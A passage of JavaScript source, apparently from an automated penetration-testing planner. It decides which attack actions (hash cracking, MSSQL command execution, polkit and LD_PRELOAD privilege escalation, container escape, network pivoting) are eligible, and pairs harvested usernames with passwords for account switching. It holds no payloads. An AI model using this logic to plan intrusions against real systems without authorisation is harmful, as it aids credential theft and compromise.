      if (tgtScope && f.scope && f.scope.indexOf('host:') === 0 && f.scope !== 'host:target' && f.scope !== tgtScope) continue;
      scoped.push(f);
      var fv = f.value || {};
      if (f.kind === 'foothold.linux' && (fv.user || fv.identity)) anyConcreteFh = true;
      if (/^credential\./.test(f.kind) && fv.password) anyConcreteCred = true;
    }
    if (!facts._resolvedContext && scoped.length > 0 && !anyConcreteFh && !anyConcreteCred) {
      empty.isSynthetic = true;
      return empty;
    }
    var ownedUsers = Object.create(null);
    ownedUsers.root = 1;
    var firstFootIdx = -1;
    for (var oi = 0; oi < scoped.length; oi++) {
      var of = scoped[oi], ov = of.value || {};
      if (of.kind === 'foothold.linux' || of.kind === 'ssh.authenticated' || (of.kind === 'credential.validated' && ov.outcome === 'accepted' && (ov.service === 'ssh' || ov.service === 'su'))) {
        if (firstFootIdx < 0 && (of.kind === 'foothold.linux' || of.kind === 'ssh.authenticated')) firstFootIdx = oi;
        var ou = String(ov.user || ov.identity || ov.username || '').replace(/^.*[\\/]/, '').split('@')[0].trim().toLowerCase();
        if (ou) ownedUsers[ou] = 1;
      }
    }
    var ownedPasswordMap = Object.create(null);
    for (var opi = 0; opi < scoped.length; opi++) {
      var opf = scoped[opi], opv = opf.value || {};
      if (opf.kind === 'credential.available' || opf.kind === 'credential.plaintext' || opf.kind === 'credential.validated' || opf.kind === 'credential.candidate' || opf.kind === 'ssh.authenticated') {
        var opu = String(opv.user || opv.username || '').replace(/^.*[\\/]/, '').split('@')[0].trim().toLowerCase();
        var oppw = String(opv.password || '').trim();
        if (opu && oppw && ownedUsers[opu]) ownedPasswordMap[oppw] = 1;
      }
    }
    var localUsers = [], localUserSet = Object.create(null);
    for (var ui = 0; ui < scoped.length; ui++) {
      var uf = scoped[ui], uv = uf.value || {};
      var uArr = null;
      if (uf.kind === 'host.users' && Array.isArray(uv.users)) uArr = uv.users;
      else if (uf.kind === 'config.review' && uv.kind === 'passwd' && Array.isArray(uv.users)) uArr = uv.users;
      if (!uArr) continue;
      for (var uj = 0; uj < uArr.length; uj++) {
        var rawU = String(uArr[uj] || '').trim();
        var lowU = rawU.toLowerCase();
        if (!rawU || LINUX_SYSTEM_ACCOUNTS_RE.test(lowU) || localUserSet[lowU]) continue;
        localUserSet[lowU] = rawU;
        if (!ownedUsers[lowU]) localUsers.push(rawU);
      }
    }
    var hasLocalUserRoster = Object.keys(localUserSet).length > 0;
    var pairedUsers = [], pairedUserSeen = Object.create(null);
    var pairedPws = [], standalonePws = [], seenPw = Object.create(null);
    for (var ci = (firstFootIdx >= 0 ? firstFootIdx + 1 : 0); ci < scoped.length; ci++) {
      var cf = scoped[ci], cv = cf.value || {};
      if (!/^(?:credential\.(?:candidate|available|plaintext|password)|web\.cms)$/.test(cf.kind)) continue;
      if (tgtScope && cf.scope && cf.scope !== tgtScope && cf.scope !== 'host:target') continue;
      if (cv.speculativeCrossDomainReuse || cf.source === 'cross-host-reuse' || cv.vaultUnlockOnly || cv.secret_purpose === 'vault_unlock' || cv.kind === 'keepass_master' || cv.method === 'keepass' || cv.hash_type === 'archive') continue;
      if (Array.isArray(cv.values)) {
        for (var cvi = 0; cvi < cv.values.length; cvi++) {
          var cvItem = String(cv.values[cvi] || '').trim();
          if (cvItem && cvItem.length >= 4 && !ownedPasswordMap[cvItem] && !seenPw[cvItem]) {
            seenPw[cvItem] = 1;
            standalonePws.push(cvItem);
          }
        }
      }
      if (cf.kind === 'web.cms') continue;
      var cPw = String(cv.password || '').trim();
      var cUser = String(cv.user || cv.username || '').replace(/^.*[\\/]/, '').split('@')[0].trim();
      var cUserLow = cUser.toLowerCase();
      if (cUser && !ownedUsers[cUserLow] && !LINUX_SYSTEM_ACCOUNTS_RE.test(cUserLow)) {
        if (!hasLocalUserRoster || localUserSet[cUserLow]) {
          var canonU = localUserSet[cUserLow] || cUser;
          if (!pairedUserSeen[cUserLow]) {
            pairedUserSeen[cUserLow] = 1;
            pairedUsers.push(canonU);
          }
          if (cPw && !ownedPasswordMap[cPw] && !seenPw[cPw]) {
            seenPw[cPw] = 1;
            pairedPws.push(cPw);
          }
          continue;
        }
      }
      if (cPw && !ownedPasswordMap[cPw] && !seenPw[cPw]) {
        seenPw[cPw] = 1;
        standalonePws.push(cPw);
      }
    }
    var finalUsers = pairedUsers.slice();
    for (var lui = 0; lui < localUsers.length; lui++) {
      var lu = localUsers[lui], luLow = lu.toLowerCase();
      if (!pairedUserSeen[luLow]) {
        pairedUserSeen[luLow] = 1;
        finalUsers.push(lu);
      }
    }
    var finalPasswords = pairedPws.concat(standalonePws);
    return {
      users: finalUsers,
      passwords: finalPasswords,
      ownedUsers: ownedUsers,
      ownedPasswordMap: ownedPasswordMap,
      isSynthetic: false
    };
  }

  var _FTP_WEBROOT_PROOF_RE = /^(?:iisstart\.(?:htm|html|png)|aspnet_client|web\.config|index\.(?:php|html?|aspx?|jsp)|default\.(?:aspx?|htm|html)|wp-config\.php|wwwroot|public_html|htdocs)$/i;
  function hasFtpWebrootProof(facts, hasFtpWebrootCfg) {
    if (hasFtpWebrootCfg) return true;
    if (!facts || typeof facts.values !== 'function') return false;
    return (facts.values('ftp.files') || []).some(function (fv) {
      if (!fv) return false;
      var filesArr = Array.isArray(fv.files) ? fv.files : (fv.file ? [fv.file] : []);
      return filesArr.some(function (fn) {
        var s = String(fn || '').trim();
        if (!s) return false;
        var base = s.split(/[\\/]/).pop();
        return _FTP_WEBROOT_PROOF_RE.test(base) || /(?:^|[\\/])(?:wwwroot|public_html|htdocs|aspnet_client)(?:[\\/]|$)/i.test(s);
      });
    });
  }
  function hasActionableSshCred(facts) {
    if (!facts || typeof facts.has !== 'function') return true;
    if (facts.has('ssh.authenticated')) return true;
    var allF = (facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts))
      ? facts._resolvedContext.allScopedFacts
      : (Array.isArray(facts.facts) ? facts.facts : []);
    if (!allF.length) return true;
    var curTgt = (facts._resolvedContext && facts._resolvedContext.target) || (facts.context && facts.context.target) || '';
    var tgtScope = curTgt ? ('host:' + curTgt) : '';
    var refutedUsers = Object.create(null);
    var hasSshRefute = false, lastRefuteIdx = -1;
    for (var i = 0; i < allF.length; i++) {
      var f = allF[i];
      if (!f || !f.value) continue;
      if (tgtScope && f.scope && /^host:/.test(f.scope) && f.scope !== 'host:target' && f.scope !== tgtScope) continue;
      var svc = String(f.value.service || '').toLowerCase();
      var isSshValReject = f.kind === 'credential.validation' && svc === 'ssh' && (f.state === 'refuted' || f.value.outcome === 'rejected');
      var isSshLogonFail = f.kind === 'blocker.logon_failure' && svc === 'ssh' && f.state !== 'refuted';
      if (isSshValReject || isSshLogonFail) {
        hasSshRefute = true;
        lastRefuteIdx = i;
        var ru = String(f.value.user || f.value.username || '').trim().toLowerCase();
        refutedUsers[ru || '*'] = 1;
      }
    }
    if (!hasSshRefute) return true;
    var keyKinds = ['loot.ssh_key', 'credential.ssh_key', 'credential.certificate'];
    for (var ki = 0; ki < keyKinds.length; ki++) {
      var kvals = (typeof facts.values === 'function') ? (facts.values(keyKinds[ki]) || []) : [];
      if (kvals.some(function (v) { return v && !v.unvalidatedOnTarget && !v.reuseHypothesis; })) return true;
    }
    for (var fi = 0; fi < allF.length; fi++) {
      var cf = allF[fi];
      if (!cf || cf.state !== 'supported' || !cf.value) continue;
      if (tgtScope && cf.scope && /^host:/.test(cf.scope) && cf.scope !== 'host:target' && cf.scope !== tgtScope) continue;
      if (!/^credential\.(?:available|plaintext|password|candidate)$/.test(cf.kind || '')) continue;
      if (cf.value.speculativeCrossDomainReuse || cf.value.unvalidatedOnTarget || cf.value.reuseHypothesis) continue;
      if (!(cf.value.password || cf.value.secret)) continue;
      var cu = String(cf.value.user || cf.value.username || '').trim().toLowerCase();
      if (!cu || refutedUsers[cu]) continue;
      if (refutedUsers['*'] && fi <= lastRefuteIdx) continue;
      return true;
    }
    return false;
  }

  Action.prototype._eligibleImpl = function (facts, preHave, preFam) {
    var fastHave = canUseFastHave(facts, preHave) ? preHave : null;
    if (this.id === 'validate-web-panel' && facts) {
      var vpAll = (facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts))
        ? facts._resolvedContext.allScopedFacts
        : (Array.isArray(facts.facts) ? facts.facts : []);
      var hasPanelSurfElig = !!(fastHave
        ? (fastHave['vuln.vestacp'] || fastHave['vuln.usermin'] || fastHave['vuln.webmin'] || fastHave['web.login_form'] || fastHave['port:8083'] || fastHave['port:20000'] || fastHave['port:10000'])
        : (facts.has('vuln.vestacp') || facts.has('vuln.usermin') || facts.has('vuln.webmin') || facts.has('web.login_form') || facts.has('port:8083') || facts.has('port:20000') || facts.has('port:10000')));
      if (!hasPanelSurfElig) return false;
      var hasPanelSecElig = vpAll.some(function (f) {
        return f && f.state === 'supported' && (f.kind === 'credential.available' || f.kind === 'credential.plaintext') && f.value && (f.value.password || f.value.secret);
      }) || (typeof facts.values === 'function' && (facts.values('credential.available') || []).concat(facts.values('credential.plaintext') || []).some(function (v) {
        return v && (v.password || v.secret);
      }));
      if (!hasPanelSecElig) return false;
    }
    if (facts && facts.forAction && (!facts.context || facts.context.actionId !== this.id)) {
      if (facts._resolvedContext) {
        if (actionBlockedByInvariantGate(this, facts, fastHave, preFam)) return false;
        if (!(facts._resolvedContext.locus === 'overview' && !actionNeedsForActionContext(this, facts, fastHave))) {
          var action = this, candidates = facts.forActionContexts ? facts.forActionContexts(this) : [facts.forAction(this)];
          return candidates.some(function (candidate) { return action.eligible(candidate); });
        }
      } else {
        var action2 = this, candidates2 = facts.forActionContexts ? facts.forActionContexts(this) : [facts.forAction(this)];
        return candidates2.some(function (candidate) { return action2.eligible(candidate); });
      }
    }
    // True when the target's OS and proven facts satisfy this action's prerequisites.
    var osOk2 = (fastHave && preFam !== undefined) ? osCompatibleWithFamily(facts, preFam, this.os, this) : osCompatible(facts, this.os, this);
    if (!osOk2) return false;
    var hasFactFn = null;
    for (var i = 0; i < this.requires_all.length; i++) {
      var rk2 = this.requires_all[i];
      if (fastHave ? fastHave[rk2] : facts.has(rk2)) continue;
      if (!hasFactFn) hasFactFn = fastHave ? function (k) { return !!fastHave[k]; } : function (k) { return facts.has(k); };
      if (hasActionReqKind(this, hasFactFn, rk2, facts)) continue;
      return false;
    }
    if (this.requires_any.length) {
      var any = false;
      for (var j = 0; j < this.requires_any.length; j++) {
        var yk2 = this.requires_any[j];
        if (fastHave ? fastHave[yk2] : facts.has(yk2)) { any = true; break; }
        if (!hasFactFn) hasFactFn = fastHave ? function (k) { return !!fastHave[k]; } : function (k) { return facts.has(k); };
        if (hasActionReqKind(this, hasFactFn, yk2, facts)) { any = true; break; }
      }
      if (!any && !credentialProbeAllowed(this, facts)) return false;
    }
    if (this.id === 'crack-ntlm') {
      var ntCheck = collectUncrackedNtlmHashes(facts);
      if (facts._resolvedContext || ntCheck.hasConcreteNtlmInput) {
        if (!ntCheck.hashes.length) return false;
        if (isCrackNtlmMootByRootedAdDomain(facts, ntCheck)) return false;
      }
    }
    if (this.id === 'nmap-version-scripts') {
      var degVerElig = getDegradedNmapState(facts);
      if (degVerElig.degraded && !degVerElig.quickRecovered) return false;
    }
    if (this.id === 'runas-savedcred-exec') {
      var hasCmdkey = facts.has('privesc.stored_creds') || (typeof facts.values === 'function' && (facts.values('privesc.stored_credentials') || []).some(function (v) {
        return !v || !Array.isArray(v.kinds) || v.kinds.indexOf('cmdkey') >= 0;
      }));
      if (!hasCmdkey) return false;
    }
    if (this.id === 'keepass-dump-recover' && !hasMatchingLootFile(facts, /(?:\.(?:kdbx|kdb|dmp)$|keepass)/i, ['loot.keepass_dump']) && !hasKeePassHashEvidence(facts)) {
      return false;
    }
    if (this.id === 'access-db-export' && !hasMatchingLootFile(facts, /\.(?:mdb|accdb)$/i, [])) {
      return false;
    }
    if (this.id === 'ole-macro-analysis' && !hasMatchingLootFile(facts, /\.(?:docm|dotm|xlsm|xltm|xlam|pptm|potm|ppam|doc|xls|ppt|msg|oft)$/i, [])) {
      return false;
    }
    if (this.id === 'vhd-mount-sam-extract' && !hasMatchingLootFile(facts, /(?:\.(?:vhd|vhdx)$|WindowsImageBackup)/i, [])) {
      return false;
    }
    if (this.id === 'crack-archive' && !hasMatchingLootFile(facts, /\.(?:zip|rar|7z)$/i, ['hash.pkzip', 'hash.archive', 'hash.rar', 'hash.7z'])) {
      return false;
    }
    var hasMatchingCue = function (checkKinds, cueRe, extraTrueKinds) {
      if (Array.isArray(extraTrueKinds)) {
        for (var eti = 0; eti < extraTrueKinds.length; eti++) {
          if (facts.has && facts.has(extraTrueKinds[eti])) return true;
        }
      }
      if (typeof facts.values !== 'function') return true;
      var cVals = [];
      for (var cki = 0; cki < checkKinds.length; cki++) {
        var kv = facts.values(checkKinds[cki]);
        if (kv && kv.length) cVals = cVals.concat(kv);
      }
      if (!cVals.length) return false;
      var sawNonEmpty = false;
      for (var cvi = 0; cvi < cVals.length; cvi++) {
        var cvObj = cVals[cvi];
        if (!cvObj) continue;
        var sVal = typeof cvObj === 'string' ? cvObj : JSON.stringify(cvObj);
        if (sVal && sVal !== '{}') {
          sawNonEmpty = true;
          if (cueRe.test(sVal)) return true;
        }
      }
      return !sawNonEmpty;
    };
    if (this.id === 'sqlite-table-extract' && !hasMatchingCue(['loot.files', 'loot.material', 'web.exposed_artifact', 'web.file_leak', 'privesc.backup_files'], /sqlite|\.(?:db|sqlite3?|db3)\b/i, ['db.sqlite_file', 'db.sqlite'])) {
      return false;
    }
    if (this.id === 'vnc-decrypt' && !hasMatchingCue(['config.review', 'loot.files', 'loot.material'], /vnc|\.vnc\b|ultravnc|tightvnc|realvnc/i, ['hash.vnc', 'service.vnc', 'vnc.reachable'])) {
      return false;
    }
    if (this.id === 'cisco-decrypt' && !hasMatchingCue(['loot.material', 'config.review', 'loot.files', 'hash.crackable'], /cisco|enable\s+(?:secret|password)|password\s+7\s+[0-9a-fA-F]{4,}|\$1\$[A-Za-z0-9./]{1,8}\$|\.(?:cfg|conf)\b[^\r\n]*ios/i, ['hash.cisco', 'hash.md5crypt'])) {
      return false;
    }
    if (this.id === 'chm-payload-exec' && !hasMatchingCue(['loot.files', 'loot.material', 'privesc.leads', 'privesc.backup_files'], /\.chm\b|\bhh\.exe\b|compiled\s+html/i, ['privesc.chm'])) {
      return false;
    }
    if (this.id === 'gpg-private-key-decrypt' && !hasMatchingCue(['loot.files', 'loot.material', 'config.review', 'privesc.backup_files'], /\.(?:gpg|pgp|asc|kbx)\b|PGP\s+PRIVATE\s+KEY|gnupg/i, ['file.gpg', 'loot.gpg'])) {
      return false;
    }
    if (this.id === 'git-repo-forensics' && !hasMatchingCue(['loot.files', 'loot.material', 'config.review', 'privesc.leads', 'privesc.backup_files'], /(?:^|[\\/"'\s])\.git(?:[\\/"'\s]|$)|git[_\s-]?repo/i, [])) {
      return false;
    }
    if (this.id === 'gnu-screen-root-attach' && !hasMatchingCue(['privesc.process_lead', 'privesc.suid', 'privesc.suid_candidate', 'privesc.sudo_rights', 'privesc.leads'], /\b(?:screen|tmux)\b|\/run\/screen/i, ['vuln.screen_suid'])) {
      return false;
    }
    if (this.id === 'polkit-abuse' && !facts.has('vuln.polkit') && !hasMatchingCue(['privesc.kernel_exploit', 'exploit.candidate'], /\b(?:polkit|pkexec|pwnkit|CVE-2021-4034|CVE-2021-3560)\b/i, [])) {
      return false;
    }
    if (this.id === 'systemd-timer-abuse' && !facts.has('privesc.systemd_timer') && !facts.has('privesc.writable_systemd_unit') && !facts.has('privesc.writable_service') && !facts.has('privesc.cron_writable')) {
      return false;
    }
    if (this.id === 'windows-namedpipe-impersonation' && !facts.has('privesc.named_pipe') && !facts.has('privesc.namedpipe') && !hasMatchingCue(['privesc.leads', 'config.review', 'loot.material'], /\\\\\.\\pipe\\|\bnamed[_\s-]?pipe\b|\bspoolss\b/i, [])) {
      return false;
    }
    if (this.id === 'npm-package-privesc' && !hasMatchingCue(['privesc.sudo', 'privesc.sudo_binary', 'privesc.sudo_rights'], /\bnpm\b/i, [])) {
      return false;
    }
    if (this.id === 'linux-ld-preload' && !hasMatchingCue(['privesc.sudo', 'privesc.sudo_rights'], /\b(?:LD_PRELOAD|LD_LIBRARY_PATH)\b/i, ['privesc.ld_preload'])) {
      return false;
    }
    if (this.id === 'python-library-hijack' && !facts.has('privesc.python_hijack')
        && !hasMatchingCue(['privesc.sudo', 'privesc.sudo_rights', 'privesc.cron', 'privesc.cron_writable', 'privesc.library_or_script_hijack', 'privesc.root_scheduled_script'], /\.py\b|PYTHONPATH|python[23]?/i, [])) {
      return false;
    }
    if (this.id === 'container-escape' && facts.has('privesc.docker_group') && facts.has('foothold.linux')
        && !facts.has('privesc.capability') && !facts.has('privesc.capabilities')
        && !hasMatchingCue(['privesc.container', 'privesc.leads', 'config.review'], /kubepods|kubernetes|serviceaccount|CAP_SYS_ADMIN/i, [])) {
      return false;
    }
    if (this.id === 'recon-snmp' && facts.has('scan.nmap.udp') && !facts.has('port:161') && !facts.has('snmp.reachable') && !facts.has('service.snmp')) {
      return false;
    }
    if (this.id === 'idor' && !facts.has('web.parameterized') && !facts.has('web.param_candidate') && !facts.has('web.idor_candidate')) {
      if (!hasNonTrivialWebPaths(facts)) return false;
    }
    if (this.id === 'check-subdomain-takeover' && !facts.has('host.fqdn') && !facts.has('host.domain') && !facts.has('dns.zone') && !facts.has('dns.a_record') && !facts.has('web.vhost')) {
      var stHostVals = (typeof facts.values === 'function') ? (facts.values('host.hostname') || []) : [];
      var hasMultiLabelHost = stHostVals.some(function (hv) {
        var hn = String((hv && (hv.hostname || hv.name || hv)) || '').trim();
        return Boolean(hn && hn.indexOf('.') > 0 && !/^(?:\d{1,3}\.){3}\d{1,3}$/.test(hn));
      });
      if (!hasMultiLabelHost) return false;
    }
    if ((this.id === 'pivot-ligolo' || this.id === 'ligolo-tunnel-pivot') && !facts.has('host.multihomed') && !facts.has('network.subnet_candidate') && !facts.has('pivot.candidate')) {
      var pivTgt = (facts.context && facts.context.target) || (facts._resolvedContext && facts._resolvedContext.target) || '';
      var pivSlash24 = /^(\d{1,3}\.\d{1,3}\.\d{1,3})\.\d{1,3}$/.test(pivTgt) ? pivTgt.replace(/\.\d+$/, '.0/24') : '';
      if (pivSlash24 && typeof facts.values === 'function') {
        var neighVals = (facts.values('scan.local.neighbors') || []).concat(facts.values('host.arp_neighbor') || []);
        var hasNonLocalNeigh = neighVals.some(function (nv) {
          if (!nv) return false;
          var ips = [];
          if (nv.ip) ips.push(nv.ip);
          if (Array.isArray(nv.hosts)) ips = ips.concat(nv.hosts);
          if (Array.isArray(nv.neighbors)) nv.neighbors.forEach(function (x) { ips.push(typeof x === 'string' ? x : (x && x.ip)); });
          return ips.some(function (ip) {
            var s = String(ip || '').trim();
            return /^\d{1,3}(?:\.\d{1,3}){3}$/.test(s) && s !== pivTgt && !/^(?:127\.|169\.254\.|224\.|239\.|255\.|0\.)/.test(s) && s.replace(/\.\d+$/, '.0/24') !== pivSlash24;
          });
        });
        if (!hasNonLocalNeigh) return false;
      }
    }
    if ((this.id === 'pivot-reach-listener' || (this.id === 'pivot-chisel-socks' && !facts.has('host.multihomed') && !facts.has('scan.local.neighbors') && !facts.has('pivot.candidate') && !facts.has('network.subnet_candidate') && !facts.has('host.arp_neighbor')))
        && !facts.has('pivot.portforward_candidate') && facts.has('scan.local.listeners') && typeof facts.values === 'function') {
      var lstVals = facts.values('scan.local.listeners') || [];
      var extPortFacts = {};
      var hasExtScanElig = facts.has('ports.open');
      if (Array.isArray(facts.facts)) {
        for (var epli = 0; epli < facts.facts.length; epli++) {
          var epf = facts.facts[epli];
          if (!epf || epf.state !== 'supported') continue;
          var epMatch = /^port:(\d+)$/.exec(epf.kind || '');
          if (epMatch) {
            hasExtScanElig = true;
            extPortFacts[parseInt(epMatch[1], 10)] = 1;
          } else if (epf.kind === 'ports.open' && epf.value && Array.isArray(epf.value.ports)) {
            hasExtScanElig = true;
            epf.value.ports.forEach(function (epVal) {
              var pn = parseInt(typeof epVal === 'object' ? epVal.port : epVal, 10);
              if (!isNaN(pn)) extPortFacts[pn] = 1;
            });
          }
        }
      }
      if (hasExtScanElig && lstVals.length > 0) {
        var hasInternalListenerSvc = lstVals.some(function (lv) {
          if (!lv || lv.externalOnly === true) return false;
          if (Array.isArray(lv.internalPorts)) return lv.internalPorts.length > 0;
          var pArr = Array.isArray(lv.ports) ? lv.ports : (Array.isArray(lv) ? lv : []);
          return pArr.some(function (item) {
            if (typeof item === 'string' && /^(?:127\.|::1\b|\[::1\])/.test(item.trim())) return true;
            var pn = parseInt(typeof item === 'object' ? item.port : (typeof item === 'string' && item.indexOf(':') >= 0 ? item.split(':').pop() : item), 10);
            return pn >= 1 && pn < 49152 && !extPortFacts[pn] && [135, 139, 445, 3389, 5985, 5986, 47001].indexOf(pn) < 0;
          });
        });
        if (!hasInternalListenerSvc) return false;
      }
    }
    if (this.id === 'mysql-loot' || this.id === 'mysql-outfile-rce') {
      var hasMysqlDbSession = typeof facts.values === 'function' && (facts.values('db.session') || []).some(function (v) {
        return v && (v.service === 'mysql' || v.engine === 'mysql' || /mysql|mariadb/i.test(String(v.tool || '')));
      });
      var hasMysqlDbCreds = facts.has('db.creds') && !facts.has('port:1433') && !facts.has('mssql.reachable');
      var hasMysqlEvidence = facts.has('port:3306') || facts.has('port:3307') || facts.has('service.mysql')
        || facts.has('mysql.reachable') || facts.has('mysql.local_only')
        || hasMysqlDbSession || hasMysqlDbCreds
        || hasActionReqKind(this, function (k) { return facts.has(k); }, 'port:3306', facts);
      if (!hasMysqlEvidence) return false;
    }
    if (this.id === 'mssql-xp-cmdshell' || this.id === 'mssql-linked-server') {
      var hasMssqlEvidence = facts.has('port:1433') || facts.has('service.ms-sql-s') || facts.has('service.mssql')
        || facts.has('mssql.reachable');
      if (!hasMssqlEvidence) return false;
      if (this.id === 'mssql-xp-cmdshell' && facts.has('db.admin') && !facts.has('mssql.sysadmin')) {
        var hasMssqlAdminVal = typeof facts.values !== 'function'
          || (facts.values('db.admin') || []).some(function (v) { return !v || !v.engine || v.engine === 'mssql'; });
        if (!hasMssqlAdminVal) return false;
      }
    }
    if ((this.id === 'crack-kerberoast' || this.id === 'crack-asrep-offline' || this.id === 'usermin-rce' || this.id === 'lxd-container-privesc') && root.OBOL && root.OBOL.packs && typeof root.OBOL.packs.actions === 'function') {
      var dupCanonElig = this.id === 'crack-kerberoast' ? 'crack-tgs' : (this.id === 'crack-asrep-offline' ? 'crack-asrep' : (this.id === 'usermin-rce' ? 'usermin-auth-rce' : 'lxc-lxd-escape'));
      var actsElig = root.OBOL.packs.actions();
      if (actsElig && actsElig.length) {
        var hasEligCanon = false;
        for (var aei = 0; aei < actsElig.length; aei++) {
          if (actsElig[aei] && actsElig[aei].id === dupCanonElig) { hasEligCanon = true; break; }
        }
        if (hasEligCanon) return false;
      }
    }
    if (this.id === 'pivot-sshuttle' && (facts.has('os.windows') || facts.has('foothold.windows') || hostOsFamily(facts) === 'windows')) {
      return false;
    }
    if ((this.id === 'pivot-sshuttle' || this.id === 'pivot-ssh-dynamic' || this.id === 'pivot-ssh-portforward') && (facts._resolvedContext || facts.has('ports.open') || facts.has('host.up'))) {
      if (!(facts.has('foothold.linux') || facts.has('ssh.authenticated'))) return false;
      if (!(facts.has('ssh.authenticated') || facts.has('ssh.reachable') || facts.has('port:22') || facts.has('port:2222'))) return false;
    }
    if (this.id === 'ssh-key-login' && !facts.has('loot.ssh_key') && !facts.has('credential.ssh_key')) {
      if (!hasMatchingCue(['credential.certificate'], /openssh|-cert\.pub\b|\bssh[-_]?cert\b/i, [])) return false;
    }
    if (this.id === 'linux-remote-exec' && !hasActionableSshCred(facts)) {
      return false;
    }
    if (this.id === 'linux-user-switch') {
      if (facts.has('access.admin') || facts.has('access.root') || facts.has('objective.root_flag')) return false;
      var swInfo = computeLinuxSwitchCandidates(facts);
      if (!swInfo.isSynthetic) {
        if (!facts.has('host.kernel') && !facts.has('privesc.leads') && !facts.has('host.local_enum')) return false;
        if (!swInfo.users.length || !swInfo.passwords.length) return false;
      }
    }
    function filterSwitchableWinCreds(rawList, wTgt, ownedMap) {
      var wScope = wTgt ? ('host:' + wTgt) : '';
      var rejMap = Object.create(null), posMap = Object.create(null);
      for (var ri = 0; ri < rawList.length; ri++) {
        var rf = rawList[ri];
        if (!rf || !rf.value) continue;
        if (wScope && rf.scope && rf.scope.indexOf('host:') === 0 && rf.scope !== 'host:target' && rf.scope !== wScope) continue;
        var rvu = String(rf.value.user || rf.value.username || rf.value.principal || '').replace(/^.*[\\/]/, '').split('@')[0].trim().toLowerCase();
        if (!rvu) continue;
        if ((rf.state === 'refuted' && rf.kind === 'credential.validation') || (rf.state === 'supported' && /^blocker\.(?:logon_failure|account_disabled|account_locked|password_expired)$/.test(rf.kind))) {
          rejMap[rvu] = 1;
        } else if (rf.state === 'supported' && /^(?:credential\.validated|(?:smb|winrm|rdp|ssh|ldap|mssql)\.authenticated)$/.test(rf.kind)) {
          posMap[rvu] = 1;
        }
      }
      var anyConcrete = false, validSwitch = false;
      for (var wci = 0; wci < rawList.length; wci++) {
        var wcf = rawList[wci];
        if (!wcf || (wcf.state && wcf.state !== 'supported') || !wcf.value) continue;
        if (wScope && wcf.scope && wcf.scope.indexOf('host:') === 0 && wcf.scope !== 'host:target' && wcf.scope !== wScope) continue;
        if (!/^credential\.(?:available|plaintext|password|validated)$/.test(wcf.kind)) continue;
        var cv = wcf.value;
        var wpw = String(cv.password || cv.secret || '').trim();
        var wcu = String(cv.user || cv.username || '').replace(/^.*[\\/]/, '').split('@')[0].trim().toLowerCase();
        if (wpw || wcu) anyConcrete = true;
        var isVault = !!(cv.vaultUnlockOnly || cv.secret_purpose === 'vault_unlock' || cv.kind === 'keepass_master' || cv.method === 'keepass' || cv.hash_type === 'archive' || wcu === 'keepass_master' || /\$$/.test(wcu));
        if (isVault || !wpw || !wcu || (ownedMap && ownedMap[wcu])) continue;
        if (cv.speculativeCrossDomainReuse || cv.unvalidatedOnTarget) continue;
        if (rejMap[wcu] && !posMap[wcu]) continue;
        var isWebDbOrigin = !!(cv.hash_type === 'md5' || /^(?:hashcat_md5|john_md5)$/i.test(String(cv.method || '')) || /^(?:sqlite|web_db|database)$/i.test(String(cv.via || cv.source || '')));
        if (isWebDbOrigin && !posMap[wcu]) continue;
        validSwitch = true;
      }
      return { anyConcrete: anyConcrete, validSwitch: validSwitch };
    }
    if (this.id === 'windows-user-switch') {
      if (facts.has('access.admin') || facts.has('access.system') || facts.has('objective.root_flag')) return false;
      var wRaw = (facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts))
        ? facts._resolvedContext.allScopedFacts
        : (Array.isArray(facts.facts) ? facts.facts : []);
      var wTgt = (facts.context && facts.context.target) || (facts._resolvedContext && facts._resolvedContext.target) || '';
      var wScope = wTgt ? ('host:' + wTgt) : '';
      var wOwned = Object.create(null), wAnyFh = false;
      for (var wi = 0; wi < wRaw.length; wi++) {
        var wf = wRaw[wi];
        if (!wf || (wf.state && wf.state !== 'supported')) continue;
        if (wScope && wf.scope && wf.scope.indexOf('host:') === 0 && wf.scope !== 'host:target' && wf.scope !== wScope) continue;
        var wv = wf.value || {};
        if (wf.kind === 'foothold.windows' || wf.kind === 'winrm.authenticated' || wf.kind === 'access.shell' || wf.kind === 'access.desktop') {
          var wu = String(wv.user || wv.identity || wv.username || '').replace(/^.*[\\/]/, '').split('@')[0].trim().toLowerCase();
          if (wu) { wOwned[wu] = 1; wAnyFh = true; }
        }
      }
      if (wAnyFh) {
        var swEval = filterSwitchableWinCreds(wRaw, wTgt, wOwned);
        if (swEval.anyConcrete && !swEval.validSwitch) return false;
      }
    }
    if (this.id === 'validate-credential') {
      var vcAllFs = (facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts))
        ? facts._resolvedContext.allScopedFacts
        : (Array.isArray(facts.facts) ? facts.facts : []);
      var vcSawCred = false, vcHasNonVault = false;
      for (var vci = 0; vci < vcAllFs.length; vci++) {
        var vcf = vcAllFs[vci];
        if (!vcf || (vcf.state && vcf.state !== 'supported')) continue;
        if (!/^credential\.(?:available|plaintext|password|ntlm_hash|hash|ssh_key|certificate|reuse_candidate)$/.test(vcf.kind || '')) continue;
        var vcv = vcf.value || {};
        vcSawCred = true;
        var vcIsVault = !!(vcv.vaultUnlockOnly || vcv.secret_purpose === 'vault_unlock' || vcv.kind === 'keepass_master' || vcv.method === 'keepass' || vcv.hash_type === 'archive' || /^keepass_master$/i.test(String(vcv.user || '')));
        if (!vcIsVault) { vcHasNonVault = true; break; }
      }
      if (vcSawCred && !vcHasNonVault) return false;
    }
    if (this.id === 'bloodyad-acl' || this.id === 'ad-acl-abuse') {
      var hasLdapHostScan = facts.has('ports.open') || facts.has('scan.nmap.quick') || facts.has('scan.nmap.version') || facts.has('scan.nmap.full');
      if (hasLdapHostScan && !isTargetDomainController(facts)) return false;
    }
    if (this.id === 'fix-acl-reauth' && !facts.has('ad.group_joined') && !facts.has('ad.control_paths') && !facts.has('ad.domain_control')) {
      return false;
    }
    if (this.id === 'heartbleed' && !facts.has('vuln.heartbleed')) {
      var hbWin = hostOsFamily(facts) === 'windows' || (facts.has('os.windows') && !facts.has('os.linux'));
      if (hbWin) return false;
      var hbSurfaces = [];
      if (typeof facts.values === 'function') {
        ['web.server', 'service.version', 'tls.info', 'ssh.banner', 'ports.open', 'port:443', 'port:8443', 'port:80', 'service.http', 'service.https', 'service.https-alt'].forEach(function (fk) {
          (facts.values(fk) || []).forEach(function (v) {
            if (!v) return;
            if (typeof v === 'string') hbSurfaces.push(v);
            else {
              if (v.raw) hbSurfaces.push(String(v.raw));
